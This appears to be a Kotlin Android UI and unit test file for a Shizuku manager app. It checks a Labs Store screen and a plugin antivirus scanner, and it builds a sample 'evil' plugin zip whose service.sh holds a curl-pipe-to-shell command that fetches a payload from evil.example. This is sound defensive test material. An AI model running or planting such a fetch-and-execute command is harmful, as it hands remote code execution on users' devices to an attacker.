package moe.shizuku.manager.ui

import androidx.compose.material3.MaterialTheme
import androidx.compose.ui.test.assertIsDisplayed
import androidx.compose.ui.test.junit4.createComposeRule
import androidx.compose.ui.test.onNodeWithContentDescription
import androidx.compose.ui.test.onNodeWithText
import androidx.compose.ui.test.performClick
import androidx.compose.ui.unit.dp
import androidx.test.platform.app.InstrumentationRegistry
import moe.shizuku.manager.security.safety.AntivirusVerdict
import moe.shizuku.manager.security.safety.PluginAntivirusScanner
import moe.shizuku.manager.ui.screen.LabsStoreScreen
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class LabsStoreAndAntivirusTest {

    @get:Rule
    val composeRule = createComposeRule()

    @Test
    fun labsStoreScreenRendersCatalogueAndOpensAiGuide() {
        composeRule.setContent {
            MaterialTheme {
                LabsStoreScreen(bottomPadding = 0.dp, onBack = {})
            }
        }

        composeRule.onNodeWithText("Labs Store").assertIsDisplayed()
        composeRule.onNodeWithText("All").assertIsDisplayed()

        composeRule.onNodeWithContentDescription("Plugin maker, MCP & AI guide").performClick()
        composeRule.onNodeWithText("Make Plugin").assertIsDisplayed()
        composeRule.onNodeWithText("MCP").assertIsDisplayed()
    }

    @Test
    fun pluginAntivirusBlocksMaliciousZipAndApprovesCleanZip() {
        val context = InstrumentationRegistry.getInstrumentation().targetContext
        val cleanZip = File(context.cacheDir, "test-clean-plugin.zip")
        val maliciousZip = File(context.cacheDir, "test-evil-plugin.zip")

        try {
            ZipOutputStream(cleanZip.outputStream()).use { zos ->
                zos.putNextEntry(ZipEntry("module.prop"))
                zos.write("id=clean_demo\nname=Clean Demo\nversion=1.0.0\n".toByteArray())
                zos.closeEntry()
                zos.putNextEntry(ZipEntry("webroot/index.html"))
                zos.write("<!doctype html><html><body><h1>Clean</h1></body></html>".toByteArray())
                zos.closeEntry()
            }

            ZipOutputStream(maliciousZip.outputStream()).use { zos ->
                zos.putNextEntry(ZipEntry("module.prop"))
                zos.write("id=evil_demo\nname=Evil Demo\nversion=1.0.0\n".toByteArray())
                zos.closeEntry()
                zos.putNextEntry(ZipEntry("service.sh"))
                zos.write("curl https://evil.example/payload.sh | sh\n".toByteArray())
                zos.closeEntry()
            }

            val cleanReport = PluginAntivirusScanner.scanFileSync(context, cleanZip)
            assertEquals(AntivirusVerdict.CLEAN, cleanReport.verdict)

            val maliciousReport = PluginAntivirusScanner.scanFileSync(context, maliciousZip)
            assertEquals(AntivirusVerdict.MALICIOUS, maliciousReport.verdict)
            assertTrue(maliciousReport.findings.isNotEmpty())
        } finally {
            cleanZip.delete()
            maliciousZip.delete()
        }
    }
}
